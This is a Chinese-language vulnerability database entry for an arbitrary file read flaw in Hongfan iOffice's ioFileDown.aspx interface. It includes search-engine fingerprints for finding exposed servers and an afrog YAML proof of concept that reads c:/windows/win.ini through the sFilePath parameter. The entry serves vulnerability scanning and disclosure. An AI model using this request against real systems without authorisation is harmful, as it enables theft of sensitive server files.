---
title: 'hongfan-ioffice-iofiledown-fileread: 红帆 iOffice ioFileDown 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: iOffice ioFileDown
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-ioffice-iofiledown-fileread.yaml
biupoc_url: https://poc.biu.life/ti/DEwsPbeWAiBbUirxBbx8qp79J7Ln3pjTiMqFEcPSH0t4Q3k_ntAr76UEUlIrMhckq-Dm4-8LMTcITEepRr9WYHS-JLEL666doysB5niJLEao4zYPTtZRZJwicHdI0xYDe0JKzdiUlmc
references:
- https://cn-sec.com/archives/2168183.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%BA%A2%E5%B8%86OA-ioFileExport.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2898784.html
- https://www.xsssql.com/article/93.html
- https://cn-sec.com/archives/2147940.html
- https://github.com/D2550/ioffice_exp
- https://stack.chaitin.com/poc/detail/145
---

# hongfan-ioffice-iofiledown-fileread: 红帆 iOffice ioFileDown 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DEwsPbeWAiBbUirxBbx8qp79J7Ln3pjTiMqFEcPSH0t4Q3k_ntAr76UEUlIrMhckq-Dm4-8LMTcITEepRr9WYHS-JLEL666doysB5niJLEao4zYPTtZRZJwicHdI0xYDe0JKzdiUlmc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：iOffice ioFileDown
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

红帆iOffice移动办公系统，是广州红帆电脑科技有限公司基于微软.NET技术研发的，建立以笔记本、手机等便捷终端为载体实现的移动信息化系统。将智能手机、无线网络、OA系统三者有机结合，推出红帆iOffice移动办公系统，实现任何办公地点和办公时间的无缝接入，提高办公效率。红帆iOffice可接入原有的iOffice.net办公平台，用户即可以用PC管理自己的OA桌面，也可以通过移动设备（WAP手机、3G智能手机、IPAD平板电脑）访问OA系统，继续操作、浏览、管理公司的全部工作事务。ioFileDown接口处存在任意文件读取漏洞，会导致敏感数据泄露。fofa: app="红帆-ioffice"zoomeye: app:"红帆 ioffice"

## PoC

```yaml
id: hongfan-ioffice-iofiledown-fileread

info:
  name: 红帆 iOffice ioFileDown 任意文件读取漏洞
  author: fgz
  severity: high
  verified: true
  description: |-
    红帆iOffice移动办公系统，是广州红帆电脑科技有限公司基于微软.NET技术研发的，建立以笔记本、手机等便捷终端为载体实现的移动信息化系统。将智能手机、无线网络、OA系统三者有机结合，推出红帆iOffice移动办公系统，实现任何办公地点和办公时间的无缝接入，提高办公效率。红帆iOffice可接入原有的iOffice.net办公平台，用户即可以用PC管理自己的OA桌面，也可以通过移动设备（WAP手机、3G智能手机、IPAD平板电脑）访问OA系统，继续操作、浏览、管理公司的全部工作事务。ioFileDown接口处存在任意文件读取漏洞，会导致敏感数据泄露。
    fofa: app="红帆-ioffice"
    zoomeye: app:"红帆 ioffice"
  reference:
    - https://mp.weixin.qq.com/s/89oqmTU-kPx_83ZtZFdVaA
  tags: 2023,readfile,红帆
  created: 2023/11/02

rules:
  r0:
    request:
      method: GET
      path: /ioffice/prg/interface/ioFileDown.aspx?sFilePath=c:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: r0()
```

独立文件：[`pocs/2025/2025_hongfan-ioffice-iofiledown-fileread-红帆-ioffice-iofiledown-任意文件读取漏洞.yaml`](../../pocs/2025/2025_hongfan-ioffice-iofiledown-fileread-红帆-ioffice-iofiledown-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-ioffice-iofiledown-fileread.yaml
- https://cn-sec.com/archives/2168183.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%BA%A2%E5%B8%86OA-ioFileExport.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2898784.html
- https://www.xsssql.com/article/93.html
- https://cn-sec.com/archives/2147940.html
- https://github.com/D2550/ioffice_exp
- https://stack.chaitin.com/poc/detail/145
